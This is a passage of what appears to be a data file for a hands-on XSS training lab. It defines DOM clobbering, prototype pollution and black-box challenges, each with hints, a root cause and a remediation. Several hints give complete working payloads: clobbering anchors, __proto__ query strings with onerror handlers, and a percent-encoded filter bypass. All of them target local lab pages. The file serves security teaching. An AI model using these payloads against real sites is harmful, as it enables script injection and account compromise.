      "A widget loader checks window.pluginConfig for an optional script to load — useful when there's no script tag anywhere for you to find, and no JavaScript variable is ever explicitly declared for an attacker to inject into. This page allows 'safe' HTML (comments), with all scripts and event handlers stripped.",
    objective:
      "Using only allowed HTML tags (no scripts, no event handlers), get a script loaded from http://localhost:3001/dc1-payload.js.",
    hints: [
      "The vulnerable code is: var config = window.pluginConfig || {}; if (config.scriptUrl) { load a <script> from it }. Nothing on the page ever assigns window.pluginConfig — where else could that value come from?",
      "HTML elements with an id (or name) attribute are automatically exposed as global variables on window — this is DOM Clobbering. Two elements sharing the same id get grouped into a collection, and a name attribute on one of them becomes a property of that collection.",
      "Post this comment: <a id=pluginConfig><a id=pluginConfig name=scriptUrl href=\"http://localhost:3001/dc1-payload.js\">",
    ],
    rootCause:
      "The code falls back to window.pluginConfig with no check that it's an actual plain object rather than an HTML element/collection exposed by the browser's automatic named-property behavior — any injectable id/name attribute lets an attacker fully control this 'variable' despite no script execution being possible at all.",
    remediation:
      "Never trust an implicit global (window.x) without first checking its real type (e.g. it isn't a DOM Node/HTMLCollection), and strip id/name attributes from untrusted HTML just as rigorously as you'd strip event handlers.",
    targetPath: "/vuln/dc1",
  },
  {
    id: "DC2",
    title: "DOM Clobbering via getElementById",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "DOM Clobbering — explicit getElementById lookup, still clobberable",
    built: true,
    description:
      "This app's developer specifically avoided bare window globals, thinking that would prevent clobbering — the config lookup uses document.getElementById('appConfig') explicitly. Comments allow 'safe' HTML with scripts and event handlers stripped.",
    objective:
      "Using only allowed HTML tags, get a script loaded from http://localhost:3001/dc2-payload.js.",
    hints: [
      "The vulnerable code is: var el = document.getElementById('appConfig'); var url = el && el.dataset.scriptUrl; if (url) { load a <script> from it }. Explicitly looking elements up by ID feels safer than a bare global — is it?",
      "Any element you inject with id=\"appConfig\" IS the element getElementById('appConfig') returns — there's no trick needed here beyond controlling that one attribute, plus a matching data- attribute for the value this code actually reads.",
      "Post this comment: <div id=appConfig data-script-url=\"http://localhost:3001/dc2-payload.js\"></div>",
    ],
    rootCause:
      "document.getElementById() is just as clobberable as a bare window global whenever the looked-up id can be supplied by untrusted HTML — explicitly querying the DOM provides no additional protection on its own if the result's type and origin are never validated.",
    remediation:
      "Use IDs that untrusted HTML can never contain (e.g. generated, namespaced, or reserved patterns your sanitizer specifically blocks), and validate that any DOM lookup result is the expected element before trusting its data.",
    targetPath: "/vuln/dc2",
  },
  {
    id: "PP1",
    title: "Prototype Pollution via URL Parameters",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "Prototype pollution — unguarded deep-set from query string, direct gadget",
    built: true,
    description:
      "This page parses bracket-notation query parameters (like ?settings[theme]=dark) into a settings object using a small recursive helper — a very common pattern for configurable pages. That settings object is later checked for an optional debugHtml field to render.",
    objective: "Trigger window.__labImpact('PP1') by polluting Object.prototype.",
    hints: [
      "The parser builds nested paths by splitting on [ and ] with no check for special property names along the way.",
      "__proto__ is themselves just a property name string as far as a naive path-setter is concerned — writing through it doesn't set a property ON the object you passed in, it sets a property on Object.prototype itself, affecting every plain object in the whole page.",
      "Try: /vuln/pp1?__proto__[debugHtml]=<img src=x onerror=window.__labImpact('PP1')>",
    ],
    rootCause:
      "The recursive property-setter walks a user-supplied path with no check for the special names __proto__, constructor, or prototype, so a path through __proto__ writes directly onto Object.prototype — after which any plain object in the application (including ones with no relation to this feature) inherits the polluted property.",
    remediation:
      "Explicitly reject or skip __proto__, constructor, and prototype as path segments in any recursive merge/set utility, or use Object.create(null)/Map for data that will hold user-supplied keys.",
    targetPath: "/vuln/pp1",
  },
  {
    id: "PP2",
    title: "Prototype Pollution → Unrelated innerHTML Gadget",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "Prototype pollution — pollution point and exploitable sink are in unrelated features",
    built: true,
    description:
      "A theme customizer accepts nested settings via query parameters using the same kind of recursive merge helper. A completely separate notification banner feature checks an unrelated plain object for an optional bannerHtml field. These two features were written independently and don't call each other.",
    objective: "Trigger window.__labImpact('PP2') by polluting a property that a different feature happens to check.",
    hints: [
      "The theme customizer's merge helper has the same missing-guard bug as a typical vulnerable deep-merge utility — but polluting through it doesn't do anything visible in the theme customizer itself.",
      "Prototype pollution's real danger is exactly this: the pollution point and the feature that actually becomes exploitable are often completely unrelated parts of the same application. Somewhere else on this page, a plain object is checked for a bannerHtml property.",
      "Try: /vuln/pp2?__proto__[bannerHtml]=<img src=x onerror=window.__labImpact('PP2')>",
    ],
    rootCause:
      "The theme customizer's merge function pollutes Object.prototype with no guard against __proto__, and a completely unrelated notification banner feature does `if (someOptions.bannerHtml) { render it via innerHTML }` on a plain object — since that object inherits from the now-polluted Object.prototype, the two independently-written features become a working exploit chain neither developer could see in isolation.",
    remediation:
      "Guard against __proto__/constructor/prototype in every merge utility across the whole codebase, and treat 'is this property actually the object's own, via Object.hasOwn' as the default way to check for optional config fields rather than a plain truthy check.",
    targetPath: "/vuln/pp2",
  },
  {
    id: "PP3",
    title: "Prototype Pollution via Shared Clone Utility",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "Prototype pollution — vulnerable shared library function used app-wide",
    built: true,
    description:
      "This page imports a small deepClone() helper from a shared utils file — the kind of generic function that ends up copy-pasted or imported across an entire codebase. It's used here to clone user preferences from query parameters.",
    objective: "Trigger window.__labImpact('PP3') by polluting Object.prototype through the shared utility.",
    hints: [
      "View /utils.js directly — it's a real, shared file used the same way a small internal utility library would be, not a one-off inline script.",
      "deepClone() recursively copies every enumerable property it finds, including __proto__, with no special-case check at all.",
      "Try: /vuln/pp3?__proto__[widgetHtml]=<img src=x onerror=window.__labImpact('PP3')>",
    ],
    rootCause:
      "The shared deepClone() utility recursively copies properties with no guard against __proto__, so any feature in the entire application that clones user-influenced data through it can pollute Object.prototype — a single vulnerable shared utility puts every one of its callers at risk, not just the one you're looking at.",
    remediation:
      "Audit shared/vendored utility functions (clone, merge, defaults, extend) specifically for prototype-pollution guards — a fix in one shared file protects every caller at once, and a bug in one does the opposite.",
    targetPath: "/vuln/pp3",
  },
  {
    id: "DC3",
    title: "DOM Clobbering + Prototype Pollution Combined",
    category: "DOM Clobbering & Prototype Pollution",
    difficulty: "Expert",
    xssType: "Combined — clobbering supplies the string a pollution-vulnerable parser consumes",
    built: true,
    description:
      "This page has no query-string parsing of its own — but it does read an optional 'shared config link' via DOM Clobbering, and if one is found, parses that link's own query string using the same vulnerable bracket-notation settings parser from the PP labs.",
    objective:
      "Using only allowed HTML (comments; scripts and event handlers stripped), chain DOM Clobbering into the settings parser to trigger window.__labImpact('DC3').",
    hints: [
      "The vulnerable code is: var link = window.configLink; if (link && link.href) { parse the query string portion of link.href using the same settings parser as the PP labs }. There's no script or event handler needed — just an element with the right id.",
      "A single anchor tag with a matching id is enough to clobber window.configLink directly — no name-collision trick needed this time. Its href becomes a real URL string once read back.",
      "Post this comment: <a id=configLink href=\"https://example.com/?__proto__[widgetHtml]=%3Cimg%20src%3Dx%20on%65rror%3Dwindow.__labImpact('DC3')%3E\"> — the payload is percent-encoded (and \"onerror\" is split with %65) specifically so it survives this page's own HTML filter, which would otherwise mistake the literal text for a real attribute; URLSearchParams decodes it correctly once it's parsed as a query string.",
    ],
    rootCause:
      "DOM Clobbering supplies an attacker-controlled URL with no JavaScript execution needed at all, and that URL's query string is then fed into the same unguarded bracket-notation parser as the PP labs — two independently-exploitable weaknesses (a clobberable implicit reference, and a pollution-vulnerable parser) compose into one chain that needs no script tags, event handlers, or URL parameters on the page itself.",
    remediation:
      "Fix both weaknesses independently — validate that window.configLink is a real, expected value before use (defeats clobbering) and guard __proto__/constructor/prototype in the settings parser (defeats pollution) — either fix alone breaks this specific chain.",
    targetPath: "/vuln/dc3",
  },
];

// ---------------------------------------------------------------------------
// Phase 8 — Black-Box / Real-World (built)
// ---------------------------------------------------------------------------
// Deliberately undisclosed: no xssType hints at the vulnerability class, and
// descriptions/hints describe app behavior rather than naming a technique.

const BLACKBOX: LabContent[] = [
  {
    id: "BB1",
    title: "Internal Docs Search",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed",
    built: true,
    description:
      "An internal documentation search tool with three controls: a search box, a category dropdown, and a sort order. Explore the app and find the flag — nothing here tells you what kind of vulnerability you're looking for.",
    objective: "Explore the application, find the vulnerability, and trigger window.__labImpact('BB1').",
    hints: [
      "Test every input independently. Not all of them behave the same way — some are handled safely, at least one isn't.",
      "Once you find where your input gets reflected back unescaped, figure out exactly what HTML context it lands in before crafting a payload.",
      "One of the three controls accepts arbitrary values directly via the URL, even though the UI only ever offers a dropdown for it.",
    ],
    rootCause:
      "The sort-order parameter is reflected into the page with no output encoding, while the other two parameters are handled correctly — a classic case of inconsistent encoding across otherwise-similar-looking inputs.",
    remediation:
      "Encode all reflected output consistently, and don't assume a parameter is safe because the UI only offers a fixed set of values for it.",
    targetPath: "/vuln/bb1",
  },
  {
    id: "BB2",
    title: "Customer Support Portal",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed",
    built: true,
    description:
      "A customer support portal where you can submit tickets and browse a small public FAQ. Explore the whole application, including anywhere a staff member or administrator might interact with content you control.",
    objective: "Find the vulnerability and trigger window.__labImpact('BB2').",
    hints: [
      "Submitting a ticket shows you a plain confirmation on purpose — that's not where anything renders back.",
      "Think about who else eventually looks at ticket content, and where that might happen in this application.",
      "Look for a link to an internal or staff-only area.",
    ],
    rootCause:
      "Ticket messages are stored and later rendered without encoding, but only on an internal staff dashboard most testers wouldn't think to check — impact often depends on who ends up viewing stored data, not just where it was submitted.",
    remediation:
      "Encode output on internal/admin tooling exactly as rigorously as public-facing pages.",
    targetPath: "/vuln/bb2",
  },
  {
    id: "BB3",
    title: "Task Manager",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed",
    built: true,
    description:
      "A single-page task manager. Tasks can be created, viewed, and filtered without the page ever reloading. Explore how it manages state and renders content.",
    objective: "Find the vulnerability and trigger window.__labImpact('BB3').",
    hints: [
      "Watch the URL as you interact with the app — does anything change there as you navigate between views?",
      "Not every vulnerability requires a request to the server at all. Consider what happens entirely inside your browser.",
      "Try adding a task, then look closely at how the 'view task' link is constructed and what happens when you follow one directly.",
    ],
    rootCause:
      "The task detail view reads a task title from the URL fragment and renders it via innerHTML with no encoding — a purely client-side DOM XSS with no server round trip involved at all.",
    remediation:
      "Treat any client-side source (URL fragment, query string, storage, etc.) as untrusted and encode it before rendering, exactly as you would server-side input.",
    targetPath: "/vuln/bb3",
  },
  {
    id: "BB4",
    title: "Marketplace Reviews",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed",
    built: true,
    description:
      "A marketplace product page with customer reviews. The review form clearly filters some input — try obviously dangerous payloads first and see what happens to them before concluding anything is fully safe.",
    objective: "Find the vulnerability and trigger window.__labImpact('BB4').",
    hints: [
      "A straightforward <script> tag gets altered somehow rather than left alone — work out exactly what the filter is doing to your input, character by character.",
      "Once you understand the filter, you'll also notice your (filtered) review text lands inside an HTML attribute, not the page body — that matters for what kind of payload can work at all.",
      "You'll likely need to combine a filter-bypass technique with an attribute-breakout technique in the same payload.",
    ],
    rootCause:
      "The review text passes through a case-sensitive keyword filter (bypassable with mixed-case tag names) and is then inserted into a quoted HTML attribute with no attribute-specific encoding — two separate weak points that must both be worked around in the same payload.",
    remediation:
      "Filter/encode case-insensitively and match encoding to the actual rendering context (attribute vs. body) — and prefer a real allowlist-based sanitizer over custom filter logic entirely.",
    targetPath: "/vuln/bb4",
  },
  {
    id: "BB5",
    title: "Content Moderation Queue",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed",
    built: true,
    description:
      "A community platform where users can report posts for moderator review. Explore both the reporting flow and anywhere reports might later be reviewed.",
    objective: "Find the vulnerability and trigger window.__labImpact('BB5').",
    hints: [
      "Reporting a post asks for an optional reason — think about who reads that text and when.",
      "The report reason isn't shown back to you anywhere in the normal reporting flow — that's intentional, not a dead end.",
      "Look for a moderator-facing view of pending reports.",
    ],
    rootCause:
      "Report reasons are stored and rendered unescaped on the moderator review queue — a privileged-viewer-only stored XSS, identical in mechanism to a public comment field but easy to overlook because regular users never see the vulnerable render themselves.",
    remediation:
      "Apply the same output encoding standards to moderator/admin-only views as to any public-facing feature — these are common blind spots specifically because they feel 'internal' and low-risk.",
    targetPath: "/vuln/bb5",
  },
  {
    id: "BB6",
    title: "Full Kill Chain: Helpdesk",
    category: "Black-Box / Real-World",
    difficulty: "Pro",
    xssType: "Black-box — technique not disclosed, multi-step",
    built: true,
    description:
      "A helpdesk application with a live-chat widget preview feature and a ticket submission system. This is the most open-ended lab in the academy — there is more than one vulnerability here, and finding one doesn't mean you've found the one this lab is actually asking for.",
    objective:
      "Find the highest-impact vulnerability in this application and trigger window.__labImpact('BB6') — hint: the flag confirms only when you reach the highest-privilege render path, not just any working payload.",
    hints: [
      "The chat widget preview reflects a theme parameter unescaped — that's real, but it's not the finding this lab is really testing. Keep exploring after you find it.",
      "The ticket system stores what you submit. Think about the support-portal pattern from earlier in this category: where would a submitted ticket eventually be reviewed by staff?",
      "Chain your thinking, not necessarily your payloads: find the reflected issue to confirm the app has weak output encoding generally, then go find where stored content reaches the highest-privilege viewer.",
    ],
    rootCause:
      "The chat widget preview has a straightforward reflected XSS, but the application's real high-impact vulnerability is stored ticket content rendered unescaped on the internal staff dashboard — the reflected bug is real but low-impact (requires tricking a specific victim into clicking a crafted link), while the stored one compromises anyone on staff who simply does their normal job of reviewing tickets.",
    remediation:
      "Fix every output-encoding gap you find, but prioritize remediation by realistic impact and required attacker effort — a stored vulnerability reaching privileged users deserves faster turnaround than a reflected one requiring a victim to click a specific link.",
    targetPath: "/vuln/bb6",
  },
];

export const LABS: LabMeta[] = [
  ...REFLECTED,
  ...STORED,
  ...CONTEXTS,
  ...DOM,
  ...FILTERS,
  ...FRAMEWORK,
  ...CSP_TT,
  ...CLOBBER,
  ...BLACKBOX,
];

export function getLabContent(id: string): LabContent | undefined {
  return [
    ...REFLECTED,
    ...STORED,
    ...CONTEXTS,
    ...DOM,
    ...FILTERS,
    ...FRAMEWORK,
    ...CSP_TT,
    ...CLOBBER,
    ...BLACKBOX,
  ].find((l) => l.id === id);
}

export function getLabMeta(id: string): LabMeta | undefined {
  return LABS.find((l) => l.id === id);
}

export function labsByCategory(category: Category): LabMeta[] {
  return LABS.filter((l) => l.category === category);
}
